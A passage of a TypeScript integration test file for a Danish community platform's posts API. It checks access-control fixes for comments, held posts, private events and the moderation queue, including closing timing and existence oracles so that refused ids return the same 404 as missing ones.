 *   a TIMING ORACLE — an anonymous poller learns, to the poll interval, that
 *   something happened inside a container `GET /events/{id}` answers 404 for;
 *
 *   a §1.10 VIOLATION IN ITS OWN TERMS — nothing on the rendered page changed,
 *   yet the token moved, so every poller of every public group hosting a
 *   private event re-fetches a whole page on hidden activity. That half is
 *   asserted for a MEMBER too: the member may read the event, and the event's
 *   rows are still not on this page.
 *
 * The controls below are what keep the fix from being "watch less": a
 * reaction, a vote and a poll on a row the page DOES render must all still
 * move the token.
 */
describe("the group feed's state token does not watch a private event's discussion", () => {
  let feedG: SeededGroup;
  let feedMember: SeededUser;
  let feedEventId: number;
  let eventPost: number;
  let groupPost: number;

  const stateOf = async (user?: SeededUser): Promise<string> => {
    const res = await get(`/api/v1/groups/${feedG.slug}/posts`, user);
    expect(res.statusCode).toBe(200);
    return res.json<{ meta: { state: string } }>().meta.state;
  };

  const poll = async (token: string, user?: SeededUser) => {
    const res = await get(
      `/api/v1/groups/${feedG.slug}/posts?ifChanged=${encodeURIComponent(token)}`,
      user,
    );
    expect(res.statusCode).toBe(200);
    return res.json<{ data: unknown; meta: { state: string } }>();
  };

  beforeAll(async () => {
    feedG = await createGroup({ privacyLevel: "public_group", slug: uniq("feedvaert") });
    feedMember = await createUser({ name: "Feedmedlem" });
    await createMembership(feedMember.id, feedG.id, { role: "member" });
    await createMembership(author.id, feedG.id, { role: "member" });
    cookies[feedMember.id] = await signIn(feedMember.id);

    const [evt] = await admin<{ id: number }[]>`
      INSERT INTO events (author_id, title, starts_at, is_private)
      VALUES (${author.id}, 'Skjult begivenhed', now() + interval '7 days', true)
      RETURNING id`;
    feedEventId = Number(evt!.id);
    await admin`INSERT INTO event_groups (event_id, group_id)
                VALUES (${feedEventId}, ${feedG.id})`;
    const [ep] = await admin<{ id: number }[]>`
      INSERT INTO posts (container_type, container_id, group_id, author_id,
                         body_raw, body_html)
      VALUES ('event', ${feedEventId}, ${feedG.id}, ${author.id},
              'SKJULT-BEGIVENHEDSOPSLAG', '<p>SKJULT-BEGIVENHEDSOPSLAG</p>')
      RETURNING id`;
    eventPost = Number(ep!.id);

    groupPost = await createPost({
      groupId: feedG.id,
      authorId: author.id,
      bodyRaw: "Almindeligt opslag",
    });
  });

  it("holds the token still when a reaction lands inside the private event", async () => {
    for (const who of [undefined, feedMember]) {
      const token = await stateOf(who);
      expect((await poll(token, who)).data).toBeNull();

      await admin`INSERT INTO reactions (post_id, user_id, emoji)
                  VALUES (${eventPost}, ${member.id}, '👍')`;
      try {
        const after = await poll(token, who);
        expect(
          after.meta.state,
          `principal ${who ? who.id : "anonymous"}`,
        ).toBe(token);
        expect(after.data).toBeNull();
      } finally {
        await admin`DELETE FROM reactions WHERE post_id = ${eventPost}`;
      }
    }
  });

  it("holds it still for a poll and a vote inside the private event", async () => {
    const token = await stateOf();
    const [pl] = await admin<{ id: number }[]>`
      INSERT INTO polls (post_id, name, status, type)
      VALUES (${eventPost}, 'Skjult', 'open', 'regular')
      RETURNING id`;
    const pollId = Number(pl!.id);
    try {
      expect((await poll(token)).meta.state).toBe(token);

      const [opt] = await admin<{ id: number }[]>`
        INSERT INTO poll_options (poll_id, digest, html)
        VALUES (${pollId}, ${`d${pollId}`}, 'A') RETURNING id`;
      await admin`INSERT INTO poll_votes (poll_id, poll_option_id, user_id)
                  VALUES (${pollId}, ${Number(opt!.id)}, ${member.id})`;
      expect((await poll(token)).meta.state).toBe(token);

      await admin`UPDATE polls SET status = 'closed' WHERE id = ${pollId}`;
      expect((await poll(token)).meta.state).toBe(token);
    } finally {
      await admin`DELETE FROM poll_votes WHERE poll_id = ${pollId}`;
      await admin`DELETE FROM poll_options WHERE poll_id = ${pollId}`;
      await admin`DELETE FROM polls WHERE id = ${pollId}`;
    }
  });

  /** THE CONTROL: the same three writes on a row the page renders MUST move it. */
  it("still moves the token for a reaction on an ordinary group post", async () => {
    const token = await stateOf();
    await admin`INSERT INTO reactions (post_id, user_id, emoji)
                VALUES (${groupPost}, ${member.id}, '🎉')`;
    try {
      const after = await poll(token);
      expect(after.meta.state).not.toBe(token);
      expect(after.data).not.toBeNull();
    } finally {
      await admin`DELETE FROM reactions WHERE post_id = ${groupPost}`;
    }
  });

  it("still moves the token for a poll and a vote on an ordinary group post", async () => {
    const token = await stateOf();
    const [pl] = await admin<{ id: number }[]>`
      INSERT INTO polls (post_id, name, status, type)
      VALUES (${groupPost}, 'Synlig', 'open', 'regular')
      RETURNING id`;
    const pollId = Number(pl!.id);
    try {
      const opened = await poll(token);
      expect(opened.meta.state).not.toBe(token);

      const [opt] = await admin<{ id: number }[]>`
        INSERT INTO poll_options (poll_id, digest, html)
        VALUES (${pollId}, ${`v${pollId}`}, 'A') RETURNING id`;
      await admin`INSERT INTO poll_votes (poll_id, poll_option_id, user_id)
                  VALUES (${pollId}, ${Number(opt!.id)}, ${member.id})`;
      const voted = await poll(opened.meta.state);
      expect(voted.meta.state).not.toBe(opened.meta.state);

      await admin`UPDATE polls SET status = 'closed' WHERE id = ${pollId}`;
      expect((await poll(voted.meta.state)).meta.state).not.toBe(voted.meta.state);
    } finally {
      await admin`DELETE FROM poll_votes WHERE poll_id = ${pollId}`;
      await admin`DELETE FROM poll_options WHERE poll_id = ${pollId}`;
      await admin`DELETE FROM polls WHERE id = ${pollId}`;
    }
  });
});

/**
 * A COMMENT IS A POST, AND `PATCH /posts/{id}` HAS TO BE ABLE TO EDIT ONE
 *
 * §2.6 #49/#50 states the premise in the spec's own words — the thread and one
 * comment's replies are "the same operation at different depths, because a
 * comment *is* a post" — #53 deletes a comment at `DELETE /posts/{id}`, and
 * `CommentCapabilitiesSchema` ships `can.edit`, computed as `isAuthor`, on
 * every comment in every thread. D11 binds that in BOTH directions: a `can`
 * that says true means the route succeeds.
 *
 * It did not. `readPostDetail` re-read the subject through
 * `findPostAsAuthor` → `hydrateFeed`, which carries `isNull(posts.parentId)`,
 * so the handler answered 404 for EVERY comment id — after `updatePostBody`,
 * `replaceAttachments` and `replaceMentions` had already run, which the 404
 * then rolled back. So no comment was editable anywhere on /api/v1 while
 * `PUT /theta/posts/:id/edit` still edited them on the legacy surface: a
 * capability the port dropped silently at step 4.
 *
 * The other half of the defect is the STATUS. §1.5: a write whose subject the
 * viewer may read is refused 403, never 404 — the rule this handler's own
 * comment states two hundred lines above the bug.
 */
describe("PATCH /api/v1/posts/{id} on a comment", () => {
  const patch = (id: number, user: SeededUser, payload: Record<string, unknown>) =>
    app.inject({
      method: "PATCH",
      url: `/api/v1/posts/${id}`,
      headers: { cookie: cookies[user.id]!, "x-theta-client": "web" },
      payload,
    });

  let mine: number;

  beforeAll(async () => {
    mine = await createPost({
      groupId: publicG.id,
      authorId: author.id,
      bodyRaw: "Min kommentar",
      parentId: postId,
    });
  });

  it("advertises can.edit on the author's own comment", async () => {
    const thread = await get(`/api/v1/posts/${postId}/comments`, author);
    const row = thread
      .json<{ data: { id: number; can: { edit: boolean } }[] }>()
      .data.find((c) => c.id === mine);
    expect(row?.can.edit).toBe(true);
  });

  it("edits it, and the row really changes", async () => {
    const res = await patch(mine, author, { bodyMarkdown: "Rettet kommentar" });
    expect(res.statusCode).toBe(200);
    expect(res.json().data.id).toBe(mine);
    expect(res.json().data.bodyMarkdown).toBe("Rettet kommentar");

    const [row] = await admin<{ body_raw: string }[]>`
      SELECT body_raw FROM posts WHERE id = ${mine}`;
    expect(row!.body_raw).toBe("Rettet kommentar");
  });

  it("refuses somebody else's comment with 403, not 404 (§1.5)", async () => {
    const res = await patch(mine, member, { bodyMarkdown: "Ikke min" });
    expect(res.statusCode).toBe(403);
    expect(res.json().error.code).toBe("forbidden");
  });

  it("leaves the thread readable and the counters intact", async () => {
    const thread = await get(`/api/v1/posts/${postId}/comments`, member);
    expect(thread.statusCode).toBe(200);
    const row = thread
      .json<{ data: { id: number; bodyHtml: string }[] }>()
      .data.find((c) => c.id === mine);
    expect(row?.bodyHtml).toContain("Rettet kommentar");
  });
});

/**
 * The moderation queue can render an event-container flag.
 *
 * `hydrateFlaggedContent` hard-filtered `container_type = 'group'`, so every
 * flag raised on a post inside an EVENT discussion — the automatic
 * "Afventer godkendelse" hold that `approval_mode` raises, and a member's own
 * report — came back with NO ROW, and `assembleFlags` serialized it with
 * `content: null` and `can.dismiss: true`. The verdict that publishes the text
 * was cast by a moderator who had no way to read it.
 *
 * Group moderation was widened into event discussions on purpose; this is the
 * half of that widening that was never built. The predicate is the CONTAINER
 * half — `postContainerVisible` — and not "no filter", so the row is admitted
 * on exactly the terms `/events/*` admits it: a moderator of the discussion
 * group is an effective member of a hosting group and resolves it, and a
 * principal the event refuses still gets nothing.
 *
 * Asserted at the repository, because that is where the predicate is and where
 * both halves of the bug meet (`src/data/events.ts#eventPostsPage` carries
 * `heldPostVisible` for the same row).
 */
describe("hydrateFlaggedContent and a post inside an event", () => {
  let modG: SeededGroup;
  let mod: SeededUser;
  let outsider: SeededUser;
  let heldPost: number;
  let privEventId: number;

  beforeAll(async () => {
    modG = await createGroup({ privacyLevel: "public_group", slug: uniq("modvaert") });
    mod = await createUser({ name: "Moderatoren" });
    outsider = await createUser({ name: "Udenforstaaende" });
    await createMembership(mod.id, modG.id, { role: "moderator" });
    await createMembership(author.id, modG.id, { role: "member" });

    const [evt] = await admin<{ id: number }[]>`
      INSERT INTO events (author_id, title, starts_at, is_private)
      VALUES (${author.id}, 'Begivenhed med moderation', now() + interval '7 days', true)
      RETURNING id`;
    privEventId = Number(evt!.id);
    await admin`INSERT INTO event_groups (event_id, group_id)
                VALUES (${privEventId}, ${modG.id})`;

    const [p] = await admin<{ id: number }[]>`
      INSERT INTO posts (container_type, container_id, group_id, author_id,
                         body_raw, body_html, hidden_at, hidden_reason)
      VALUES ('event', ${privEventId}, ${modG.id}, ${author.id},
              'TILBAGEHOLDT-BEGIVENHEDSTEKST', '<p>TILBAGEHOLDT-BEGIVENHEDSTEKST</p>',
              now(), 'Afventer godkendelse')
      RETURNING id`;
    heldPost = Number(p!.id);

    await admin`
      INSERT INTO moderation_flags (post_id, group_id, reason, status)
      VALUES (${heldPost}, ${modG.id}, 'Afventer godkendelse', 'pending')`;
  });

  const hydrate = (viewer: SeededUser | null) =>
    withData(
      viewer == null ? { id: null, isStaff: false } : { id: viewer.id, isStaff: false },
      (ctx) => contentRepo.hydrateFlaggedContent(ctx, [heldPost]),
    );

  it("gives the moderator the text the verdict is about", async () => {
    const found = await hydrate(mod);
    expect(found.has(heldPost)).toBe(true);
    expect(found.get(heldPost)!.bodyRaw).toBe("TILBAGEHOLDT-BEGIVENHEDSTEKST");
    // A held row, which is exactly what a queue is made of.
    expect(found.get(heldPost)!.hiddenAt).not.toBeNull();
  });

  it("gives it to the author, whom the event admits", async () => {
    expect((await hydrate(author)).has(heldPost)).toBe(true);
  });

  it("gives it to nobody the private event refuses", async () => {
    // Both are refused by the CONTAINER half: the hosting group is public, so
    // the group half alone would have handed them the body.
    expect((await hydrate(outsider)).has(heldPost)).toBe(false);
    expect((await hydrate(null)).has(heldPost)).toBe(false);
  });
});

/**
 * ...AND SO DOES `GET /posts/{id}` — THE OTHER HALF OF THE SAME WIDENING
 *
 * The round that made `PATCH /posts/{id}` and `POST /posts/{id}/hide` accept a
 * comment gave `findPostAsAuthor` an opt-in `allowComment` and opted TWO of
 * its three call sites in. The third was this handler, which re-read its
 * subject through `findPostAsAuthor(ctx, postId)` with no options — so
 * `hydrateFeed`'s `parent_id IS NULL` still fired and every comment id was a
 * 404 at the one address the surface hands out for it:
 *
 *   POST /api/v1/posts/{root}/comments -> 201, Location: /api/v1/posts/{c}
 *   GET  /api/v1/posts/{c}             -> 404      (as its own author)
 *   PATCH /api/v1/posts/{c}            -> 200, a full `Post` for that id
 *   GET  /theta/posts/{c}              -> 200, the body   (legacy, live)
 *
 * A surface that accepts a WRITE at an address it answers 404 for, including
 * the `Location` its own 201 minted. §2.6 merges legacy #51 into
 * `GET /posts/{id}` ("carries `bodyMarkdown` iff `can.edit`, so the editor
 * needs no second read") and the thread advertises `can.edit` on the row — and
 * `bodyMarkdown` for a comment is reachable at NO other /api/v1 address,
 * because `CommentSchema` carries `bodyHtml` and not the source. So the editor
 * the spec says needs no second read could not load a comment at all.
 *
 * The fix is not a third `allowComment: true`: `GET /posts/{id}` and
 * `readPostDetail` were two spellings of one document (subject read, access,
 * `assembleCards`, `can` recomputed with the real `isHidden`, `bodyMarkdown`
 * for the author) that had already drifted apart in TWO ways — the comment
 * filter and the permalink. They are one function now.
 */
describe("GET /api/v1/posts/{id} on a comment", () => {
  let mine: number;
  let held: number;
  let privateComment: number;
  let deletedComment: number;

  beforeAll(async () => {
    mine = await createPost({
      groupId: publicG.id,
      authorId: author.id,
      bodyRaw: "En kommentar med kilde",
      parentId: postId,
    });
    held = await createPost({
      groupId: publicG.id,
      authorId: member.id,
      bodyRaw: "Tilbageholdt kommentar",
      parentId: postId,
    });
    await admin`UPDATE posts SET hidden_at = now(), hidden_reason = 'afventer'
                 WHERE id = ${held}`;
    privateComment = await createPost({
      groupId: privateG.id,
      authorId: author.id,
      bodyRaw: "Privat kommentar",
      parentId: privatePostId,
    });
    deletedComment = await createPost({
      groupId: publicG.id,
      authorId: author.id,
      bodyRaw: "Slettet kommentar",
      parentId: postId,
    });
    await admin`UPDATE posts SET deleted_at = now() WHERE id = ${deletedComment}`;
  });

  it("answers at the very address its own 201 minted", async () => {
    const created = await app.inject({
      method: "POST",
      url: `/api/v1/posts/${postId}/comments`,
      headers: { cookie: cookies[author.id]!, "x-theta-client": "web" },
      payload: { bodyMarkdown: "en kommentar" },
    });
    expect(created.statusCode).toBe(201);
    const location = created.headers.location as string;
    expect(location).toBe(`/api/v1/posts/${created.json().data.id}`);

    const res = await get(location.replace("/api/v1", "/api/v1"), author);
    expect(res.statusCode).toBe(200);
    expect(res.json().data.id).toBe(created.json().data.id);
  });

  it("carries bodyMarkdown to the author — the source has no other address", async () => {
    const res = await get(`/api/v1/posts/${mine}`, author);
    expect(res.statusCode).toBe(200);
    expect(res.json().data.can.edit).toBe(true);
    expect(res.json().data.bodyMarkdown).toBe("En kommentar med kilde");
  });

  it("withholds the source from everybody else, and still serves the comment", async () => {
    const res = await get(`/api/v1/posts/${mine}`, member);
    expect(res.statusCode).toBe(200);
    expect(res.json().data.can.edit).toBe(false);
    expect(res.json().data.bodyMarkdown).toBeNull();
  });

  it("agrees with PATCH about the same id, field for field", async () => {
    const read = await get(`/api/v1/posts/${mine}`, author);
    const written = await app.inject({
      method: "PATCH",
      url: `/api/v1/posts/${mine}`,
      headers: { cookie: cookies[author.id]!, "x-theta-client": "web" },
      payload: { bodyMarkdown: "En kommentar med kilde" },
    });
    expect(written.statusCode).toBe(200);
    // The two documents are the same document. `editedAt` moves with the
    // write and `bumpedAt` with the thread refresh; nothing else may differ —
    // the permalink in particular, which used to point at a comment's own
    // page on one path and at its thread's on the other. `bodyBlocks` too:
    // the factory seeds a row from before OSO-777 (`null`), and the PATCH is
    // its first write through the renderer.
    const strip = (d: Record<string, unknown>) => {
      const { editedAt: _e, bumpedAt: _b, bodyBlocks: _k, ...rest } = d;
      return rest;
    };
    expect(strip(read.json().data)).toEqual(strip(written.json().data));
  });

  it("gives a comment the address it is actually displayed at", async () => {
    const res = await get(`/api/v1/posts/${mine}`, author);
    // Its thread's page: a comment has no page of its own, and v1 removed the
    // `#kommentar-N` anchor with `post_number` (C4).
    expect(res.json().data.permalink).toContain(`/opslag/${postId}`);
  });

  it("keeps the held rule: 404 for a member, 200 for the author and a moderator", async () => {
    expect((await get(`/api/v1/posts/${held}`, author)).statusCode).toBe(404);
    expect((await get(`/api/v1/posts/${held}`)).statusCode).toBe(404);
    expect((await get(`/api/v1/posts/${held}`, stranger)).statusCode).toBe(404);

    const asAuthor = await get(`/api/v1/posts/${held}`, member);
    expect(asAuthor.statusCode).toBe(200);
    expect(asAuthor.json().data.isHidden).toBe(true);

    const asMod = await get(`/api/v1/posts/${held}`, moderator);
    expect(asMod.statusCode).toBe(200);
    expect(asMod.json().data.isHidden).toBe(true);
  });

  it("keeps the group rule and the deleted rule", async () => {
    const denied = await get(`/api/v1/posts/${privateComment}`, stranger);
    const missing = await get(`/api/v1/posts/${MISSING_ID}`, stranger);
    expect(denied.statusCode).toBe(404);
    const strip = (b: string) => b.replace(/"requestId":"[^"]*"/, '"requestId":"*"');
    expect(strip(denied.body)).toBe(strip(missing.body));

    expect((await get(`/api/v1/posts/${deletedComment}`, author)).statusCode).toBe(404);
  });
});

/**
 * A HELD ROW MUST NOT ADVERTISE AN ACTION THAT 404s — D11, BOTH DIRECTIONS
 *
 * `postCapabilities.react` was `viewer.isActiveMember` and never consulted
 * `post.isHidden`, although `isHidden` is already on the subject and is used
 * one line above it for `hide`. Meanwhile `reactionsRepo.findVisiblePost` —
 * the reader behind `PUT`/`DELETE /posts/{id}/reaction`, `GET
 * /posts/{id}/reactions` and both poll-vote verbs — filters `hidden_at IS
 * NULL` FOR EVERYONE, deliberately: "the author and a moderator may SEE a
 * hidden post, and neither may keep INTERACTING with it."
 *
 * So every representation of a held row that a member could see — and the only
 * two principals who can see one are its author and a moderator — carried
 * `can.react: true` over a route that answers 404. The comment half was the
 * same one-token miss.
 *
 * This is the file's existing `can` ↔ route correspondence discipline applied
 * to the second axis: not "may this viewer", which was right, but "is this row
 * still in circulation", which was never asked.
 */
describe("can.react on a held post and a held comment", () => {
  let heldComment: number;

  beforeAll(async () => {
    heldComment = await createPost({
      groupId: publicG.id,
      authorId: member.id,
      bodyRaw: "Tilbageholdt, men i traaden",
      parentId: postId,
    });
    await admin`UPDATE posts SET hidden_at = now(), hidden_reason = 'afventer'
                 WHERE id = ${heldComment}`;
  });

  const react = (id: number, user: SeededUser) =>
    app.inject({
      method: "PUT",
      url: `/api/v1/posts/${id}/reaction`,
      headers: { cookie: cookies[user.id]!, "x-theta-client": "web" },
      payload: { emoji: "👍" },
    });

  it("withdraws can.react from the two principals who can still read it", async () => {
    for (const user of [author, moderator]) {
      const res = await get(`/api/v1/posts/${hiddenPostId}`, user);
      expect(res.statusCode).toBe(200);
      expect(res.json().data.isHidden).toBe(true);
      expect(res.json().data.can.react).toBe(false);
      // The other direction, against the real route.
      expect((await react(hiddenPostId, user)).statusCode).toBe(404);
    }
  });

  it("keeps can.react true on the same post once it is visible again", async () => {
    const res = await get(`/api/v1/posts/${postId}`, member);
    expect(res.json().data.can.react).toBe(true);
    expect((await react(postId, member)).statusCode).toBe(200);
  });

  it("withdraws it on a held COMMENT the moderator's thread view shows", async () => {
    const thread = await get(`/api/v1/posts/${postId}/comments?limit=100`, moderator);
    expect(thread.statusCode).toBe(200);
    const row = thread
      .json<{ data: { id: number; isHidden: boolean; can: { react: boolean } }[] }>()
      .data.find((c) => c.id === heldComment);
    expect(row).toBeDefined();
    expect(row!.isHidden).toBe(true);
    expect(row!.can.react).toBe(false);
    expect((await react(heldComment, moderator)).statusCode).toBe(404);
  });

  it("leaves an ordinary comment's can.react alone", async () => {
    const thread = await get(`/api/v1/posts/${postId}/comments?limit=100`, member);
    const row = thread
      .json<{ data: { id: number; can: { react: boolean } }[] }>()
      .data.find((c) => c.id === c1);
    expect(row!.can.react).toBe(true);
    expect((await react(c1, member)).statusCode).toBe(200);
  });
});

/**
 * A COMMENT IS ONLY AS READABLE AS ITS THREAD — the sibling of the widening
 *
 * Making `GET /posts/{id}` serve a comment is the change that makes a comment
 * ADDRESSABLE at all, and it opens the door the flag write already had a lock
 * on: a VISIBLE comment under a HELD root is reachable through no other read
 * — `GET /posts/{root}/comments` 404s the whole thread — while its id sits in
 * the same global sequence as everything else. `routes/v1/moderation.ts` spells
 * the rule out in full for `POST /posts/{id}/flags` ("A COMMENT IS ONLY AS
 * READABLE AS ITS THREAD"); this is that rule, in one function, applied to
 * every route that resolves a post from a URL-supplied id.
 *
 * The WRITE half is the same door from the other side, and it was already
 * open before this round: `POST /posts/{id}/comments` resolved its parent
 * through `findPostForWrite`, which carries no `hidden_at` filter at all, so a
 * member who is answered 404 on the READ could still post a reply to the held
 * row — 201 where a missing id gives 404, which is a per-id existence oracle
 * for withdrawn content over the whole sequence (§1.5, D7), and it leaves an
 * answer in the thread with no question above it.
 */
describe("the thread rule on every /posts/{id} operation", () => {
  let heldRoot: number;
  let visibleChild: number;
  let grandChild: number;
  let deletableChild: number;

  const send = (
    method: "POST" | "PATCH" | "PUT" | "DELETE",
    url: string,
    user: SeededUser,
    payload?: Record<string, unknown>,
  ) =>
    app.inject({
      method,
      url,
      headers: {
        cookie: cookies[user.id]!,
        "x-theta-client": "web",
        "idempotency-key": createHash("sha256")
          .update(`${method}${url}${user.id}${Math.random()}`)
          .digest("hex"),
      },
      ...(payload === undefined ? {} : { payload }),
    });

  beforeAll(async () => {
    heldRoot = await createPost({
      groupId: publicG.id,
      authorId: author.id,
      bodyRaw: "Tilbageholdt traad",
    });
    visibleChild = await createPost({
      groupId: publicG.id,
      authorId: member.id,
      bodyRaw: "Synlig kommentar i tilbageholdt traad",
      parentId: heldRoot,
    });
    grandChild = await createPost({
      groupId: publicG.id,
      authorId: member.id,
      bodyRaw: "Endnu dybere",
      parentId: visibleChild,
    });
    deletableChild = await createPost({
      groupId: publicG.id,
      authorId: member.id,
      bodyRaw: "Synlig kommentar der maa slettes hvis reglen mangler",
      parentId: heldRoot,
    });
    await admin`UPDATE posts SET hidden_at = now(), hidden_reason = 'skjult'
                 WHERE id = ${heldRoot}`;
  });

  it("404s the comment's own detail read for everyone the thread refuses", async () => {
    // Its OWN author is refused: the withdrawn thread is not theirs.
    expect((await get(`/api/v1/posts/${visibleChild}`, member)).statusCode).toBe(404);
    expect((await get(`/api/v1/posts/${visibleChild}`, stranger)).statusCode).toBe(404);
    expect((await get(`/api/v1/posts/${visibleChild}`)).statusCode).toBe(404);
    expect((await get(`/api/v1/posts/${grandChild}`, member)).statusCode).toBe(404);

    // The root's author and a moderator keep reading it — the same two
    // principals `GET /posts/{root}/comments` admits.
    expect((await get(`/api/v1/posts/${visibleChild}`, author)).statusCode).toBe(200);
    expect((await get(`/api/v1/posts/${visibleChild}`, moderator)).statusCode).toBe(200);
  });

  it("matches what GET /posts/{root}/comments answers, principal for principal", async () => {
    expect((await get(`/api/v1/posts/${heldRoot}/comments`, member)).statusCode).toBe(404);
    expect((await get(`/api/v1/posts/${heldRoot}/comments`, author)).statusCode).toBe(200);
    // #50 — the replies to one COMMENT, at the same depth rule.
    expect(
      (await get(`/api/v1/posts/${visibleChild}/comments`, member)).statusCode,
    ).toBe(404);
    expect(
      (await get(`/api/v1/posts/${visibleChild}/comments`, author)).statusCode,
    ).toBe(200);
  });

  it("refuses the reply that was the existence oracle, and does not write it", async () => {
    const before = await admin<{ n: number }[]>`
      SELECT count(*)::int AS n FROM posts WHERE parent_id = ${visibleChild}`;

    const onComment = await send(
      "POST",
      `/api/v1/posts/${visibleChild}/comments`,
      member,
      { bodyMarkdown: "svar paa skjult traad" },
    );
    const onRoot = await send("POST", `/api/v1/posts/${heldRoot}/comments`, member, {
      bodyMarkdown: "svar paa skjult rod",
    });
    const onMissing = await send(
      "POST",
      `/api/v1/posts/${MISSING_ID}/comments`,
      member,
      { bodyMarkdown: "svar paa intet" },
    );

    expect(onComment.statusCode).toBe(404);
    expect(onRoot.statusCode).toBe(404);
    // The whole point: indistinguishable from an id that was never a post.
    const strip = (b: string) => b.replace(/"requestId":"[^"]*"/, '"requestId":"*"');
    expect(strip(onComment.body)).toBe(strip(onMissing.body));
    expect(strip(onRoot.body)).toBe(strip(onMissing.body));

    const after = await admin<{ n: number }[]>`
      SELECT count(*)::int AS n FROM posts WHERE parent_id = ${visibleChild}`;
    expect(after[0]!.n).toBe(before[0]!.n);
  });

  it("still lets the two principals the thread admits answer in it", async () => {
    const mine = await send("POST", `/api/v1/posts/${heldRoot}/comments`, author, {
      bodyMarkdown: "forfatteren svarer i sin egen tilbageholdte traad",
    });
    expect(mine.statusCode).toBe(201);
    const mod = await send("POST", `/api/v1/posts/${visibleChild}/comments`, moderator, {
      bodyMarkdown: "moderatoren svarer",
    });
    expect(mod.statusCode).toBe(201);
  });

  it("refuses the edit BEFORE writing it, not after", async () => {
    const res = await send("PATCH", `/api/v1/posts/${visibleChild}`, member, {
      bodyMarkdown: "helt uskyldig tekst",
    });
    expect(res.statusCode).toBe(404);
    const [row] = await admin<{ body_raw: string }[]>`
      SELECT body_raw FROM posts WHERE id = ${visibleChild}`;
    // The refusal must not be a rolled-back write: the row is untouched and
    // `edited_at` never moved.
    expect(row!.body_raw).toBe("Synlig kommentar i tilbageholdt traad");
    const [edited] = await admin<{ edited_at: Date | null }[]>`
      SELECT edited_at FROM posts WHERE id = ${visibleChild}`;
    expect(edited!.edited_at).toBeNull();
  });

  it("refuses the edit BEFORE the body is even validated, not after", async () => {
    /**
     * The ORDER, not just the answer. `requireEditableSubject` answers a
     * `title` on a comment with a `422` naming the field — a message that
     * describes the row — and `lockPollsAndCheckVotes` can answer `409`.
     * Both are statements about a subject this caller may not read, so the
     * thread rule has to be the FIRST refusal in the handler, not the last.
     */
    const res = await send("PATCH", `/api/v1/posts/${visibleChild}`, member, {
      bodyMarkdown: "x",
      title: "en overskrift en kommentar ikke har",
    });
    expect(res.statusCode).toBe(404);
    const strip = (b: string) => b.replace(/"requestId":"[^"]*"/, '"requestId":"*"');
    const missing = await send("PATCH", `/api/v1/posts/${MISSING_ID}`, member, {
      bodyMarkdown: "x",
      title: "en overskrift en kommentar ikke har",
    });
    expect(strip(res.body)).toBe(strip(missing.body));
  });

  /**
   * THE OTHER FOUR DOORS INTO A WITHDRAWN THREAD
   * The read and the two writes above were the ones the round was pointed at.
   * Sweeping every operation `/posts/{id}` has, against every principal,
   * turned up four more — three of them answering `403` where a missing id
   * answers `404`, which is the same enumeration in a politer voice (§1.5
   * gives a WRITE a 403 only when its subject is one the viewer may READ),
   * and one answering `200`:
   *
   *   DELETE /posts/{id}           -> 403  "Du kan ikke slette dette opslag."
   *   POST   /posts/{id}/hide      -> 403  "Kun gruppens moderatorer …"
   *   POST   /posts/{id}/flags     -> 404  (already correct — its own copy of
   *                                        the rule, now the shared function)
   *   PUT    /posts/{id}/reaction  -> 200  and the ballot verbs with it
   *
   * All five now answer the 404 a missing id answers, from one function.
   */
  it("answers every operation with the 404 a missing id gets", async () => {
    const strip = (b: string) => b.replace(/"requestId":"[^"]*"/, '"requestId":"*"');
    const calls: [string, () => Promise<{ statusCode: number; body: string }>][] = [
      ["GET", () => get(`/api/v1/posts/${visibleChild}`, member) as never],
      [
        "PATCH",
        () => send("PATCH", `/api/v1/posts/${visibleChild}`, member, { bodyMarkdown: "x" }) as never,
      ],
      // Its own clone: a DELETE that is NOT refused would soft-delete the row
      // and make every assertion after it pass for the wrong reason.
      ["DELETE", () => send("DELETE", `/api/v1/posts/${deletableChild}`, member) as never],
      [
        "hide",
        () => send("POST", `/api/v1/posts/${visibleChild}/hide`, member, { reason: "x" }) as never,
      ],
      [
        "reaction",
        () => send("PUT", `/api/v1/posts/${visibleChild}/reaction`, member, { emoji: "👍" }) as never,
      ],
      ["reactions", () => get(`/api/v1/posts/${visibleChild}/reactions`, member) as never],
      ["comments", () => get(`/api/v1/posts/${visibleChild}/comments`, member) as never],
    ];
    for (const [name, call] of calls) {
      const res = await call();
      expect(`${name}:${res.statusCode}`).toBe(`${name}:404`);
    }
    // And the reaction refusal is byte-identical to a nonexistent id's, which
    // is the property that makes it not an oracle.
    const denied = await send("PUT", `/api/v1/posts/${visibleChild}/reaction`, member, {
      emoji: "👍",
    });
    const missing = await send("PUT", `/api/v1/posts/${MISSING_ID}/reaction`, member, {
      emoji: "👍",
    });
    expect(strip(denied.body)).toBe(strip(missing.body));
  });

  it("keeps the two principals the thread admits reacting inside it", async () => {
    /**
     * D11, and it is why the interaction rule here is `requireReadableThread`
     * and not a stricter rule of its own: the root's author and a moderator
     * are served this comment with `can.react: true`, so the route has to
     * honour it. (A HELD ROW is still unreactable by everybody, its author
     * included — `reactionsRepo.findVisiblePost` filters `hidden_at` for
     * every principal, and that is untouched.)
     */
    for (const user of [author, moderator]) {
      const card = await get(`/api/v1/posts/${visibleChild}`, user);
      expect(card.statusCode).toBe(200);
      expect(card.json().data.can.react).toBe(true);
      expect(
        (await send("PUT", `/api/v1/posts/${visibleChild}/reaction`, user, {
          emoji: "👍",
        })).statusCode,
      ).toBe(200);
    }
  });

  it("leaves an ordinary thread completely alone", async () => {
    expect((await get(`/api/v1/posts/${c1}`, stranger)).statusCode).toBe(200);
    expect((await get(`/api/v1/posts/${c1a}`, member)).statusCode).toBe(200);
    expect((await get(`/api/v1/posts/${c1}/comments`, stranger)).statusCode).toBe(200);
    const ok = await send("POST", `/api/v1/posts/${c1}/comments`, member, {
      bodyMarkdown: "et helt normalt svar",
    });
    expect(ok.statusCode).toBe(201);
    // The reaction probe costs one extra indexed read on every post; the
    // ordinary path must still answer.
    expect(
      (await send("PUT", `/api/v1/posts/${c1a}/reaction`, member, { emoji: "👍" }))
        .statusCode,
    ).toBe(200);
    expect(
      (await send("PUT", `/api/v1/posts/${postId}/reaction`, member, { emoji: "👍" }))
        .statusCode,
    ).toBe(200);
  });
});

/**
 * THE BALLOT ON A HELD POST — the last `can` that was a `true` over a 404
 *
 * `pollCapabilities.vote` was `isActiveMember && status === "open"` and never
 * consulted the post. Both vote verbs resolve their subject through
 * `requireReactablePost` -> `reactionsRepo.findVisiblePost`, which filters
 * `hidden_at IS NULL` for EVERY principal, so a held post's ballot advertised
 * a button that 404s — on the same document whose `can.react` had already been
 * corrected for the same reason, through the same reader.
 *
 * The fix is at the source and not at the two call sites: `PostCardExtras`
 * carries the hold per row now, so the CARD serializer stops assuming
